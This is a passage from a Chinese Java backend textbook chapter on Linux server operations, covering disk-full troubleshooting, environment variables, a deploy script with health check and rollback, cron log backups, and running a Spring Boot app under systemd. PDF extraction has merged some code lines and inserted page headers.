`zip` / `unzip` 主要用来和 Windows 用户交换文件（Ubuntu 需要 `sudo apt install zip unzip` ）： `zip -r` `logs.zip logs/` 打包， `unzip -o logs.zip -d /tmp/x` 解压。jar 文件本身就是 zip 格式， `unzip -l` `app/minimall.jar | head` 能直接列出里面的条目，50.17.6 节会用 `unzip -p` 把 jar 里的 class 文件取出来检 查。

**调试训练** **No space left on device** **现象（Symptom）**：接口间歇性报 500，日志文件停止增长，部署脚本复制 jar 时失败。 **错误信息（Error Message）**：示例输出（Ubuntu 24.04）：

```
cp: error writing '/opt/minimall/releases/minimall-20261102-101500.jar': No space left on devicedeploy@minimall-dev:~$ df -h /
Filesystem      Size  Used Avail Use% Mounted on/dev/sda1        39G   39G     0 100% /
```

应用日志中会出现 `java.io.IOException: No space left on device` ；MySQL 在磁盘满时会卡住写操 作。

**可能原因（Possible Causes）**：1. 日志没有滚动或保留天数太多；2. 堆转储（ `.hprof` ）、旧版本 jar、备份文件堆积；3. journald 日志过大；4. 文件已被删除但仍被进程打开，空间没有释放；5. 磁盘 还有空间，但 inode 用完了（海量小文件）。

**排查过程（Investigation）**：1. `df -h` 确认是哪个分区满了；2. `sudo du -h --max-depth=1 /` `2>/dev/null | sort -h | tail` 逐层往下找大目录，再用 `find / -type f -size +500M 2>/dev/null` 直 接找大文件；3. `journalctl --disk-usage` 查看系统日志的占用；4. 如果 `du` 统计出的总量明显小于 `df` 的已用量，执行 `sudo lsof +L1` ，列出“已删除但仍被打开”的文件；5. `df -i` 检查 inode。 **根本原因（Root Cause）**：本例中有人用 `rm` 删除了一个 20 GB 的日志文件，但 java 进程仍然打开着 它。在 Linux 中，文件被删除的只是目录里的名字，只要还有进程打开它，磁盘空间就不会释放， `lsof` `+L1` 的输出中能看到它被标记为 `(deleted)` 。

**修复（Fix）**：重启持有该文件的进程（ `sudo systemctl restart minimall` ）即可释放空间。以后要清 空一个正在被写入的日志，不要 `rm` ，而是用 `: > logs/huge.log` 把它截断为 0 字节。journald 占用过 大时用 `sudo journalctl --vacuum-size=500M` 清理。

**预防（Prevention）**：依靠 Spring Boot 的日志滚动（ `logging.logback.rollingpolicy.max-file-` `size` 、 `max-history` 、 `total-size-cap` ）限制日志总量；用 50.16.4 节的 cron 任务清理旧备份，旧 jar 由 50.16.3 节的部署脚本只保留最近 5 个；为磁盘使用率设置告警（第 54 章），超过 80% 就处理。

### 50.16 环境变量、Shell 脚本与 cron SHOULD KNOW

### 50.16.1 环境变量与 PATH SHOULD KNOW

第 3.3.4 节讲过环境变量与 PATH 的原理：子进程在启动时复制父进程环境变量的一份副本。在 bash 中， `VAR=value` 只创建一个 **Shell 变量**，要 `export` 之后它才会进入环境、被子进程看到：

**Shell**

```
APP_ENV=dev
bash -c 'echo "child sees: [$APP_ENV]"'
```

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作 `export APP_ENV`

```
bash -c 'echo "child sees: [$APP_ENV]"'
```

运行结果：

```
child sees: []
child sees: [dev]
```

这正是 Spring Boot 读取 `DB_PASSWORD` 、 `SPRING_PROFILES_ACTIVE` 的前提：变量必须在**启动 java 的那个进** **程的环境里**。 `echo $PATH` 查看命令搜索路径，Ubuntu 普通用户默认是

`/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin` ； `which java` 、 `command -v java` 打印 Shell 最终会执行哪个 `java` 。

想让变量每次登录都生效，写进启动文件。bash 有两类启动文件：**登录 Shell**（SSH 登录）读 `~/.profile` ，**非登录的交互式 Shell**（在已登录的终端里再开一个 bash）读 `~/.bashrc` ；Ubuntu 的 `~/.profile` 会顺带加载 `~/.bashrc` ，所以个人配置写在 `~/.bashrc` 即可，改完执行 `source ~/.bashrc` 立即 生效。对所有用户生效的配置放在 `/etc/environment` 或 `/etc/profile.d/*.sh` 。

最重要的一条：**systemd 服务和 cron 任务都不读取** `~/.profile` **、** `~/.bashrc` **与** `/etc/profile.d/*.sh` （ `/etc/environment` 也只有 Ubuntu 的 cron 会通过 PAM 读入，而且 cron 的 PATH 不受它影响）。你在 `~/.bashrc` 里 export 的 `JAVA_HOME` 、 `DB_PASSWORD` ，对 `systemctl start minimall` 启动的进程毫无影响。 服务的环境变量写在单元文件的 `Environment=` 或 `EnvironmentFile=` 中（50.17.5 节），cron 的写在 crontab 文件开头。

**调试训练** **command not found** **现象（Symptom）**：手动执行 `java -version` 一切正常，把同样的命令写进脚本，放到 cron 里或用 `sudo` 执行时却报找不到命令。

**错误信息（Error Message）**：笔者用一个只含 `/usr/bin:/bin` 的 PATH 运行检查脚本，运行结果：

```
checking java...
check-java.sh: line 3: java: command not found
exit code: 127
```

用 sudo 执行时，示例输出（Ubuntu 24.04）：

```
sudo: java: command not found
```

**可能原因（Possible Causes）**：1. 命令确实没装或拼错了；2. 程序装在 PATH 之外的目录（例如把 JDK 解压到了 `/opt/jdk-21` ，只在 `~/.bashrc` 中把它加进了 PATH）；3. sudo 使用 `/etc/sudoers` 中 `secure_path` 规定的固定 PATH，不继承你的 PATH；4. cron 的 PATH 只有 `/usr/bin:/bin` 。 **排查过程（Investigation）**：1. 在正常的终端里执行 `command -v java` ，找到它的完整路径；2. 在出 问题的环境中打印 `echo "$PATH"` （cron 中可以把它重定向到一个文件），比较两者；3. 退出码 127 就 是 Shell 的“命令找不到”，与命令运行后失败（通常是 1）可以明确区分。

**根本原因（Root Cause）**：本例 JDK 解压安装在 `/opt/jdk-21/bin` ，PATH 只在交互式 Shell 的 `~/.bashrc` 中修改过，cron 与 sudo 的环境里没有这个目录。

**修复（Fix）**：脚本、crontab 和单元文件中**一律使用绝对路径**，例如 `/usr/bin/java` 或 `/opt/jdk-` `21/bin/java` ；或者在脚本开头显式设置 `export PATH=/opt/jdk-21/bin:/usr/bin:/bin` 。用包管理器安

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

装的 JDK 会在 `/usr/bin/java` 建立链接，可以避开这类问题。 **预防（Prevention）**：任何会被“非交互”地执行的东西（脚本、cron、systemd、CI）都不要依赖个 人 Shell 的配置；在脚本里写清楚它需要的环境。

### 50.16.2 Shell 脚本基础 SHOULD KNOW

把一串命令写进文件，就是 Shell 脚本。第一行 `#!/usr/bin/env bash` 叫 **shebang**，告诉系统用 bash 解释 这个文件； `chmod +x` 之后就能用 `./deploy.sh` 执行，也可以不加权限直接 `bash deploy.sh` 。写部署脚本需 要的语法不多：

| **语法** | **含义** |
| --- | --- |
| `NAME=value` | 赋值，**等号两边不能有空格** |
| `"$NAME"` 、 `${NAME:-`默认值} 、 `${NAME:?`提示} | 取值；为空时用默认值；为空时报错退出 |
| `$(`命令) | 命令替换：把命令的输出作为值 |
| `$1` 、 `$#` 、 `$?` | 第一个参数、参数个数、上一条命令的退出码（0 表示成功） |
| ` [[ -f  `文件`  ]] ` 、 `[[ -n "$S" ]]` | 判断文件存在、字符串非空 |
| `if ...; then ...; fi` 、 `for i in $(seq 1 30); do ...;done` | 条件与循环 |
| `cmd1 && cmd2` 、 `cmd1 || cmd2` | 前者成功才执行后者；前者失败才执行后者 |

两条决定脚本安不安全的规则，笔者都实际验证过。第一，**变量一律加双引号**：

**Shell**

`NAME="Mini Mall"` ` mkdir $NAME           `_# 没加引号：变量按空格拆开，建出_`  Mini  `_和_`  Mall  `_两个目录_

`mkdir` "`$NAME`" _# 加了引号：建出一个名为_`  “Mini Mall”  `_的目录_ `ls -1`

运行结果：

```
MallMini
Mini Mall
```

第二，**脚本开头写** `set -euo pipefail` ： `-e` 任何命令失败就立即退出， `-u` 使用未定义的变量时报错， `-o` `pipefail` 管道中任何一环失败都算失败。对比下面两个脚本，它们都只有两行：复制一个不存在的 jar，然后 打印一句话。

` ---  `没有`  set -e --- ` `cp: cannot stat '/no/such/minimall.jar': No such file or directory`

```
still running: dangerous in a deploy scriptexit=0
```

` ---  `有`  set -euo pipefail --- ` `cp: cannot stat '/no/such/minimall.jar': No such file or directory`

```
exit=1
```

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 没有 set -e 的脚本在复制失败后继续往下走，退出码还是 0，调用它的人以为部署成功了。部署脚本中， “出错就停”永远比“带病继续”安全。

## 50.16.3 一个完整的部署脚本 SHOULD KNOW

### 下面的脚本把一次发布拆成 5 步：保存新版本、停止旧进程、切换符号链接、启动、健康检查；健康检查 30 次（约 60 秒）不通过就自动回滚到上一个版本。它依赖 50.17 节的目录规划与 systemd 服务：

**/opt/minimall/bin/deploy.sh** **Shell**

#!/usr/bin/env bash _# MiniMall 部署脚本：保存新版本 → 停止旧进程 → 切换版本 → 启动 → 健康检查（失败自动回滚）_ _# 用法：sudo ./deploy.sh /tmp/minimall-0.0.1-SNAPSHOT.jar_

set -euo pipefail

APP\_NAME=minimall APP\_HOME=${APP\_HOME:-/opt/minimall}

HEALTH\_URL=${HEALTH\_URL:-http://127.0.0.1:8080/actuator/health} KEEP\_RELEASES=5 _# releases/ 中保留最近几个版本_

NEW\_JAR=${1:?用法：deploy.sh \<新 jar 的路径\>} CURRENT\_LINK="$APP\_HOME/app/$APP\_NAME.jar" _# systemd 启动的永远是这个符号链接_ RELEASE="$APP\_HOME/releases/$APP\_NAME-$(date +%Y%m%d-%H%M%S).jar"

log() { echo "\[$(date '+%F %T')\] $\*"; }

\[\[ -f "$NEW\_JAR" \]\] \|\| { log "找不到文件：$NEW\_JAR"; exit 1; }

log "1/5 保存新版本 -\> $RELEASE" cp "$NEW\_JAR" "$RELEASE"

chmod 644 "$RELEASE" _# 属于 root、人人可读：应用能运行它，但改不了它_ PREVIOUS=$(readlink -e "$CURRENT\_LINK" \|\| true) _# 当前版本的真实路径，首次部署时为空_

log "2/5 停止旧进程" systemctl stop "$APP\_NAME"

log "3/5 切换版本（上一个版本：${PREVIOUS:-无}）" ln -sfn "$RELEASE" "$CURRENT\_LINK"

log "4/5 启动新版本" systemctl start "$APP\_NAME"

log "5/5 健康检查：$HEALTH\_URL" for i in $(seq 1 30); do

 body=$(curl -fsS --max-time 2 "$HEALTH\_URL" 2\>/dev/null \|\| true) if \[\[ "$body" == \*'"status":"UP"'\* \]\]; then

 log "部署成功（第 $i 次检查通过）" ls -1t "$APP\_HOME"/releases/\*.jar \| tail -n +$((KEEP\_RELEASES + 1)) \| xargs -r rm -f exit 0

 fi sleep 2

done

log "健康检查失败，最近 30 行日志：" journalctl -u "$APP\_NAME" -n 30 --no-pager \|\| true

if \[\[ -n "$PREVIOUS" \]\]; then log "回滚到 $PREVIOUS"

 ln -sfn "$PREVIOUS" "$CURRENT\_LINK" systemctl restart "$APP\_NAME"

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作 `fi`

```
exit 1
```

几处设计值得体会：

- **“保存新版本”就是备份**：每个版本都以时间戳命名留在 `releases/` 中，回滚只是把链接指回去，不需要 重新上传；成功后只保留最近 5 个，防止磁盘被旧 jar 占满。
- **jar 属于 root、权限 644**：脚本以 root 运行，复制出的文件自然属于 root；显式 `chmod 644` 是为了防 止上传的文件权限过严（例如 600）导致 minimall 读不到 jar，启动时报 `Unable to access jarfile` 。 应用可以读取、运行自己的代码，但无法篡改它。
- **健康检查不只看端口，还看内容**：进程起来了、端口在监听，不代表应用可用。 `/actuator/health` 返回 `"status":"UP"` 才说明 Spring 容器启动完成、数据库等依赖正常（第 54 章）。先把响应存进变量再匹 配，而不是 `curl | grep -q` ，是为了避开 `pipefail` 下 grep 提前退出导致 curl 写入失败、被误判为不 健康的边角情况。
- **失败时先留证据再回滚**：打印最近 30 行日志，部署者立刻知道失败原因。
- **APP\_HOME、HEALTH\_URL 可以从环境变量覆盖**：同一个脚本可以用于不同目录和端口，也便于测 试。

笔者在 Git Bash 中用测试替身代替 `systemctl` 、 `journalctl` （替身用 `java -jar` 真实地启动和停止应 用），先部署一个正常的 jar，再部署一个故意做坏的 jar（主类的 class 文件版本被改高，启动即失败），验 证了成功与回滚两条路径。运行结果（路径前缀已去掉，端口改写为 8080，替身打印的提示行与日志中的堆 栈已省略）：

` [2026-11-02 10:07:23] 1/5  `保存新版本`  -> /opt/minimall/releases/minimall-20261102-100723.jar ` ` [2026-11-02 10:07:23] 2/5  `停止旧进程

` [2026-11-02 10:07:24] 3/5  `切换版本（上一个版本：无） ` [2026-11-02 10:07:24] 4/5  `启动新版本

` [2026-11-02 10:07:25] 5/5  `健康检查：`http://127.0.0.1:8080/actuator/health` ` [2026-11-02 10:07:34]  `部署成功（第`  5  `次检查通过）

` [2026-11-02 10:07:36] 1/5  `保存新版本`  -> /opt/minimall/releases/minimall-20261102-100736.jar ` ` [2026-11-02 10:07:36] 2/5  `停止旧进程

` [2026-11-02 10:07:37] 3/5  `切换版本（上一个版本：`/opt/minimall/releases/minimall-20261102-100723.jar`） ` [2026-11-02 10:07:37] 4/5  `启动新版本

` [2026-11-02 10:07:38] 5/5  `健康检查：`http://127.0.0.1:8080/actuator/health`

| ` [2026-11-02 10:08:46]  ` | 健康检查失败，最近 | `  30  `行日志： |
| ---: | --- | --- |
| `Exception in thread "main" java.lang.UnsupportedClassVersionError: com/example/minimall/...` |  |  |
| ` [2026-11-02 10:08:46]  ` | 回滚到 | `  /opt/minimall/releases/minimall-20261102-100723.jar ` |

回滚之后再请求健康检查端点，返回 `{"status":"UP"}` ，旧版本恢复服务。这个脚本是“手工部署”的上限， 第 53 章会把它交给 CI/CD 流水线执行，第 52 章讨论蓝绿部署等不停机方案。

**开发者思维** **脚本写到什么程度就该换工具了？** 这个 50 行左右的脚本已经覆盖了一台服务器、一个应用的发布、备份与回滚。当你发现自己开始在脚 本里处理“多台服务器依次发布”“发布一半时暂停”“几个服务的先后顺序”时，就该停下来：这些 是 Ansible 这类配置管理工具、CI/CD 平台和容器编排（第 51、53 章）要解决的问题。Shell 适合把 十几条命令粘在一起，不适合承载复杂的业务逻辑。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

## 50.16.4 cron：定时任务 SHOULD KNOW

### cron 是 Linux 的定时任务服务。每个用户有一张任务表 crontab，每行一个任务，前 5 个字段是时间，后面 是要执行的命令：

┌───────── 分钟 (0-59) │ ┌─────── 小时 (0-23)

│ │ ┌───── 日 (1-31) │ │ │ ┌─── 月 (1-12)

│ │ │ │ ┌─ 星期 (0-7，0 和 7 都是周日) │ │ │ │ │

30 2 \* \* \* /opt/minimall/bin/backup-logs.sh \>\> /opt/minimall/logs/backup.log 2\>&1

| **写法** | **含义** |
| --- | --- |
| 30 2 \* \* \* | 每天 02:30 |
| \*/10 \* \* \* \* | 每 10 分钟 |
| 0 9 \* \* 1-5 | 工作日 09:00 |
| 0 3 1 \* \* | 每月 1 日 03:00 |

### crontab -e 编辑自己的任务表， crontab -l 查看， sudo crontab -u minimall -e 编辑 minimall 用户的任

### 务表（任务以 minimall 身份运行，这正是我们想要的）。上面那行调用的备份脚本如下，它打包前一天的访 问日志，并删除 30 天前的备份：

**/opt/minimall/bin/backup-logs.sh** **Shell**

#!/usr/bin/env bash _# 打包前一天的访问日志，并删除 30 天前的备份；由 cron 每天凌晨执行_

set -euo pipefail

LOG\_DIR=${LOG\_DIR:-/opt/minimall/logs} BACKUP\_DIR=${BACKUP\_DIR:-/opt/minimall/backup}

DAY=${DAY:-$(date -d yesterday +%F)} _# 形如 2026-11-01_ FILE="access\_log.$DAY.log"

if \[\[ ! -f "$LOG\_DIR/$FILE" \]\]; then echo "\[$(date '+%F %T')\] skip: $FILE not found"

 exit 0 fi

tar -czf "$BACKUP\_DIR/access-$DAY.tar.gz" -C "$LOG\_DIR" "$FILE" find "$BACKUP\_DIR" -name "access-\*.tar.gz" -mtime +30 -print -delete

echo "\[$(date '+%F %T')\] backup ok: access-$DAY.tar.gz"

### 笔者在练习目录中运行它（用 DAY=2026-11-02 指定日期，并预先放了一个 40 天前的旧备份），运行结果：

bk/access-2026-09-23.tar.gz \[2026-11-02 09:51:17\] backup ok: access-2026-11-02.tar.gz

### 第一行是被清理掉的旧备份。脚本开头那段“文件不存在就跳过”是测试时发现的：最初的版本直接执行 tar ，日志不存在时 tar 报错退出，却已经创建了一个空的 .tar.gz ，下次还会被当成有效备份。定时任务一 定要先手动跑一遍，并且测试“没有数据”的情况。

### 写 cron 任务时的三个坑：第一，cron 的环境非常干净，PATH 只有 /usr/bin:/bin ，也不读 ~/.bashrc ，

### 命令和文件都用绝对路径；第二，crontab 中的 % 有特殊含义（表示换行），命令里要写 date +\\%F ，所以

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 复杂逻辑都放进脚本；第三，一定要把输出重定向到日志文件（ \>\> ... 2\>&1 ），否则任务失败了你不会知 道，执行记录可以用 grep CRON /var/log/syslog 或 journalctl -u cron 查看。systemd 的 .timer 单元 是 cron 的现代替代品，日志直接进 journal，第 52 章介绍证书自动续期时会用到它。

### 50.17 实战训练：部署 MiniMall 并排查启动失败 MUST KNOW

这一节把整章串起来：在一台全新的 Ubuntu 24.04（WSL2 或虚拟机）上，从零部署 MiniMall，用 systemd 托管，然后逐个制造并排查六类最常见的启动失败。jar 可以用你在第 41、42 章完成的 MiniMall，也可以用本章配套的精简版（ 配套源码/章节示例/ch50-linux-deploy/ ，启动时通过 Flyway 自动 建表，只依赖 MySQL）。两者读取的环境变量相同： DB\_URL 、 DB\_USERNAME 、 DB\_PASSWORD 、 JWT\_SECRET 。

## 50.17.1 准备服务器：用户、目录与 JDK MUST KNOW

**Shell**

sudo apt update && sudo apt install -y openjdk-21-jdk-headless sudo useradd --system --user-group --home-dir /opt/minimall --no-create-home \\

 --shell /usr/sbin/nologin minimall sudo mkdir -p /opt/minimall/{app,releases,config,logs,backup,bin} /etc/minimall

sudo chown minimall:minimall /opt/minimall/logs /opt/minimall/backup _# 只有它们需要应用写入_ sudo chown root:minimall /opt/minimall/config _# 应用可读、不可改_ sudo chmod 750 /opt/minimall/logs /opt/minimall/backup /opt/minimall/config

### 用 sudo 创建的目录默认属于 root、权限 755，所以只需要把应用确实要写入的两个目录交给 minimall。完 成后的目录规划如下，它是本章所有脚本和配置的前提：

/opt/minimall/ 属于 root；应用只能写 logs/ 与 backup/ ├── app/minimall.jar -\> /opt/minimall/releases/minimall-\<时间戳\>.jar（当前版本）

├── releases/ 历次发布的 jar（root 所有、644），回滚就是把链接指回去 ├── config/ 可选：application-prod.yml（root:minimall，750）

├── logs/ 应用日志与访问日志（minimall 所有，750） ├── backup/ 日志备份（minimall 所有，cron 以 minimall 身份写入） └── bin/ deploy.sh、backup-logs.sh（root 所有，755）

/etc/minimall/minimall.env 环境变量与密钥，root:root，权限 600 /etc/systemd/system/minimall.service

### MiniMall 需要 MySQL。最省事的做法是装在同一台机器上： sudo apt install -y mysql-server （Ubuntu

### 24.04 软件源中是 MySQL 8.0，运行 MiniMall 没有问题；本书基线的 8.4 在第 51 章用 Docker 运行），然 后执行 sudo mysql 以 root 身份登录（Ubuntu 上 root 默认通过操作系统身份认证，不需要密码），创建库 和账号：

**SQL**

CREATE DATABASE minimall DEFAULT CHARACTER SET utf8mb4; CREATE USER 'minimall'@'localhost' IDENTIFIED BY '换成你自己的密码';

GRANT ALL PRIVILEGES ON minimall.\* TO 'minimall'@'localhost';

## 50.17.2 上传 jar 并手动启动一次 MUST KNOW

### 在 Windows 上打好包（第 30.14 节）后上传；如果用的是 WSL2，直接从 /mnt/c 复制即可：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**Shell**

scp target/minimall-0.0.1-SNAPSHOT.jar minimall-dev:/tmp/ _# 远程服务器_ cp /mnt/c/Users/you/minimall/target/minimall-0.0.1-SNAPSHOT.jar /tmp/ _# WSL2_

### 放进 releases/ 并建立链接，然后以 minimall 用户身份在前台启动一次，确认 jar 本身没问题：

**Shell**

cd /opt/minimall sudo cp /tmp/minimall-0.0.1-SNAPSHOT.jar releases/minimall-20261102-101500.jar

sudo chmod 644 releases/minimall-20261102-101500.jar sudo ln -sfn /opt/minimall/releases/minimall-20261102-101500.jar app/minimall.jar

sudo -u minimall env \\ DB\_URL='jdbc:mysql://localhost:3306/minimall?serverTimezone=UTC&characterEncoding=utf8' \\ DB\_USERNAME=minimall DB\_PASSWORD='换成你自己的密码' JWT\_SECRET="$(openssl rand -base64 32)" \\ java -Duser.timezone=UTC -jar app/minimall.jar --spring.profiles.active=prod

### sudo 出于安全会清空调用者的大部分环境变量，所以不能先 export DB\_PASSWORD=... 再 sudo -u minimall

### java ... ，而要用 env 变量=值 命令 把变量直接交给目标命令。 --spring.profiles.active=prod 激活第

### 30.10 节的 prod profile，精简版在这个 profile 下把日志写到 /opt/minimall/logs/ 。按第 30.15 节的习惯

### 看三行日志，运行结果（取自笔者的实测日志，长行已折行）：

2026-11-02T01:26:57.473Z INFO 69768 --- \[minimall\] \[main\] c.example.minimall.MiniMallApplication : The following 1 profile is active: "prod"

2026-11-02T01:27:05.302Z INFO 69768 --- \[minimall\] \[main\] o.s.b.w.embedded.tomcat.TomcatWebServer : Tomcat started on port 8080 (http) with context path '/'

2026-11-02T01:27:05.330Z INFO 69768 --- \[minimall\] \[main\] c.example.minimall.MiniMallApplication : Started MiniMallApplication in 9.062 seconds (process running for 9.989)

### profile 对、端口对、启动耗时正常，在另一个终端执行 curl -s localhost:8080/actuator/health 得到

### {"status":"UP"} ，说明 jar、JDK、数据库三者都没问题。回到第一个终端按 Ctrl+C 停止。这一步看似多 余，却能把“应用本身的问题”和“托管配置的问题”分开：前台能跑、交给 systemd 就失败，问题一定出 在单元文件或环境文件上。

## 50.17.3 查日志：从用户反馈到代码行 MUST KNOW

### 用户反馈：“北京时间上午 9 点 28 分左右，打开几个商品详情页都报错。”服务器日志用 UTC，换算后是

### 01:28 前后。在前面几节的工具里挑出合适的组合：

**Shell**

cd /opt/minimall awk '$1 \>= "2026-11-02T01:27:30" && $1 \< "2026-11-02T01:29:00" && $2 == "ERROR" \\

 {print $1, $NF}' logs/minimall.log _# 这段时间有哪些错误_ awk '$7 \>= 500 {print $2, $5, $7}' logs/access\_log.2026-11-02.log _# 访问日志中的 5xx_

### 运行结果：

2026-11-02T01:27:59.608Z path=/api/products/4 2026-11-02T01:28:00.280Z path=/api/products/9

2026-11-02T01:28:48.258Z path=/api/products/4 \[02/Nov/2026:01:27:59 /api/products/4 500

\[02/Nov/2026:01:28:00 /api/products/9 500 \[02/Nov/2026:01:28:48 /api/products/4 500

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 两份日志互相印证：只有商品 4 和 9 的详情接口出错，其他商品正常。接下来就是 50.7.1 节做过的 grep -A 3 ERROR ，看到 NullPointerException ... because "description" is null ，定位到

### ProductService.java:38 。整个过程不到一分钟，靠的是三个习惯：先换算时区、再缩小时间范围、最后用 两份日志交叉验证。

| **想知道什么** | **命令** |
| --- | --- |
| 刚才发生了什么 | tail -n 200 logs/minimall.log |
| 实时盯着 | tail -F logs/minimall.log \| grep --line-buffered -E "WARN\|ERROR" |
| 某个订单的完整链路 | grep -n "20261102012332690024215" logs/minimall.log |
| 某段时间的日志 | awk '$1 \>= "开始" && $1 \< "结束"' ，或 journalctl -u minimall --since ... --until... |
| 错误及其堆栈 | grep -A 30 ERROR logs/minimall.log \| less |
| 应用起不来、日志文件里没有 | journalctl -u minimall -n 100 --no-pager |

## 50.17.4 查进程与端口：四连查 MUST KNOW

### 服务“好像挂了”的时候，按顺序执行四条命令，每条回答一个问题：

**Shell**

systemctl status minimall _# 1. systemd 认为它在运行吗？_ pgrep -af minimall.jar _# 2. 进程真的在吗？命令行参数对吗？_

sudo ss -tlnp \| grep java _# 3. 在监听哪个端口？监听地址是什么？_ curl -s localhost:8080/actuator/health _# 4. 应用自己说它健康吗？_

四个答案组合起来，基本就能定位问题所在的层次：1 和 2 失败看启动日志（50.17.6 节）；3 失败说明还在 启动或端口配置不对；4 失败而 1～3 正常，说明进程活着但依赖出了问题，例如 health 返回 {"status":"DOWN"} 通常是数据库连不上；4 也正常，就按 50.11.5 节的流程往外查网络。需要更多信息时再 用 sudo -u minimall jps -lv 看 JVM 参数， top -H -p \<PID\> 看线程。

## 50.17.5 用 systemd 托管 MiniMall MUST KNOW

### 先准备环境文件。它保存数据库密码和 JWT 密钥，只有 root 能读；systemd 以 root 身份读取它，再把变

### 量交给以 minimall 身份运行的进程，所以 minimall 用户本身不需要读这个文件的权限：

**/etc/minimall/minimall.env** **INI**

_# 格式：每行 KEY=VALUE；不要写 export；它不是 shell 脚本，$(...) 不会被执行_ SPRING\_PROFILES\_ACTIVE=prod

JAVA\_OPTS=-Xms256m -Xmx512m -XX:+ExitOnOutOfMemoryError -Duser.timezone=UTC DB\_URL=jdbc:mysql://localhost:3306/minimall?serverTimezone=UTC&characterEncoding=utf8

DB\_USERNAME=minimall DB\_PASSWORD=换成你自己的密码

_# 用 openssl rand -base64 32 生成，解码后至少 32 字节（第 41 章）_ JWT\_SECRET=把生成的随机串粘贴在这里

**Shell**

sudo chown root:root /etc/minimall/minimall.env sudo chmod 600 /etc/minimall/minimall.env

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 然后是单元文件：

**/etc/systemd/system/minimall.service** **INI**

\[Unit\] Description=MiniMall Spring Boot application After=network-online.target Wants=network-online.target StartLimitIntervalSec=300 StartLimitBurst=5

\[Service\] Type=simple

User=minimall Group=minimall

WorkingDirectory=/opt/minimall EnvironmentFile=/etc/minimall/minimall.env ExecStart=/usr/bin/java $JAVA\_OPTS -jar /opt/minimall/app/minimall.jar SuccessExitStatus=143

Restart=on-failure RestartSec=5

TimeoutStopSec=45 SyslogIdentifier=minimall

\[Install\] WantedBy=multi-user.target

### 逐行解释：

| **配置** | **含义与理由** |
| --- | --- |
| Description | 显示在 systemctl status 和日志中的说明 |
| After= 、Wants=network-online.target | 网络就绪后再启动。 After 只规定顺序， Wants 才会把那个目标真正拉起来，两者要一起写。MySQL在同一台机器上时，可以再加 After=mysql.service |
| StartLimitIntervalSec=300、StartLimitBurst=5 | 300 秒内启动超过 5 次就放弃，避免配置错误时无限重启、刷屏日志。这两项属于 \[Unit\] 段 |
| Type=simple | ExecStart 启动的进程就是主进程，fork 之后即认为“启动完成”。所以 systemctl start 返回不代表应用已经可用，健康检查必不可少 |
| User= 、Group= | 以专用的 minimall 用户运行（50.9.4 节） |
| WorkingDirectory= | 工作目录。相对路径、Spring Boot 自动读取的 ./config/ 都以它为准。它属于 root、应用不可写，JVM 默认写在工作目录的堆转储会失败，所以开启堆转储时要用 -XX:HeapDumpPath=/opt/minimall/logs 指定位置 |
| EnvironmentFile= | 从文件加载环境变量。文件不存在时服务无法启动；写成 EnvironmentFile=-/etc/... 表示文件可选 |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **配置** | **含义与理由** |
| --- | --- |
| ExecStart= | 启动命令，**要写绝对路径**：systemd 不读你的 PATH，不带路径的命令只在 /usr/bin 等几个固定目录中查找，装在 /opt 下的 JDK 找不到，写全路径也不会产生歧义。 $JAVA\_OPTS 单独成词时按空白拆成多个参数；写成 ${JAVA\_OPTS} 则整体作为一个参数，JVM 会报 Invalid initial heap size: -Xms256m -Xmx512m ... （笔者实测）并拒绝启动 |
| SuccessExitStatus=143 | JVM 收到 SIGTERM 后以 143 退出，告诉 systemd 这是正常停止，否则每次 systemctl stop 之后服务都显示为 failed |
| Restart=on-failure 、RestartSec=5 | 非正常退出（非 0 且非 143 的退出码、被 SIGKILL 等信号杀死、超时）时，等待 5 秒自动重启；systemctl stop 引起的停止不会触发重启 |
| TimeoutStopSec=45 | 停止时等待 45 秒，超时才发 SIGKILL。它要大于 Spring Boot 优雅停机的默认上限 30 秒（ spring.lifecycle.timeout-per-shutdown-phase ） |
| SyslogIdentifier=minimall | journal 中的标识，日志前缀显示 minimall\[4321\] 而不是 java\[4321\] |
| WantedBy=multi-user.target | enable 时把服务挂到“多用户模式”这个开机目标下，实现开机自启 |

日志去向说明：Spring Boot 默认向控制台输出，在 systemd 下控制台就是 journal；prod profile 又配置 了 logging.file.name ，所以日志同时进入 journal 和 /opt/minimall/logs/minimall.log 。两份都留着有好 处：文件便于 grep 、 awk 和长期保留，journal 则能记录**日志系统初始化之前**的错误（50.17.6 节中 Java 版 本不对、YAML 写错、JVM 内存不足这几类报错都只出现在 journal 里）。启用并验证：

**Shell**

sudo systemctl daemon-reload sudo systemctl enable --now minimall

systemctl status minimall journalctl -u minimall -f

### systemctl status 的输出见 50.12.2 节。接着验证自动重启：用 kill -9 模拟进程意外死亡（ systemctl

### show -p MainPID --value minimall 打印主进程号）：

**Shell**

sudo kill -9 "$(systemctl show -p MainPID --value minimall)" journalctl -u minimall -n 20 --no-pager -o cat

### 示例输出（Ubuntu 24.04， -o cat 只显示消息本身；节选，只保留 systemd 自己的消息，应用重新启动打

### 印的日志已省略）：

minimall.service: Main process exited, code=killed, status=9/KILL minimall.service: Failed with result 'signal'.

minimall.service: Scheduled restart job, restart counter is at 1. Started minimall.service - MiniMall Spring Boot application.

### 5 秒后服务以新的 PID 重新运行。最后验证开机自启：虚拟机执行 sudo reboot ；WSL2 在 PowerShell 中执

### 行 wsl --shutdown ，再重新打开 Ubuntu（WSL2 的发行版在第一次被使用时启动，systemd 随之启动所有 已 enable 的服务），然后 systemctl is-active minimall 应输出 active 。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 50 章 Linux 基础与服务器操作 |
| --- | --- | --- |
| **深入原理** **给服务加上安全护栏**  | **ADVANCED** |  |
| 能做的事也更少。在 `[Service]` |  段增加： |  |

**INI**

```
NoNewPrivileges=trueProtectSystem=strict
ReadWritePaths=/opt/minimall/logsProtectHome=true
PrivateTmp=true
```

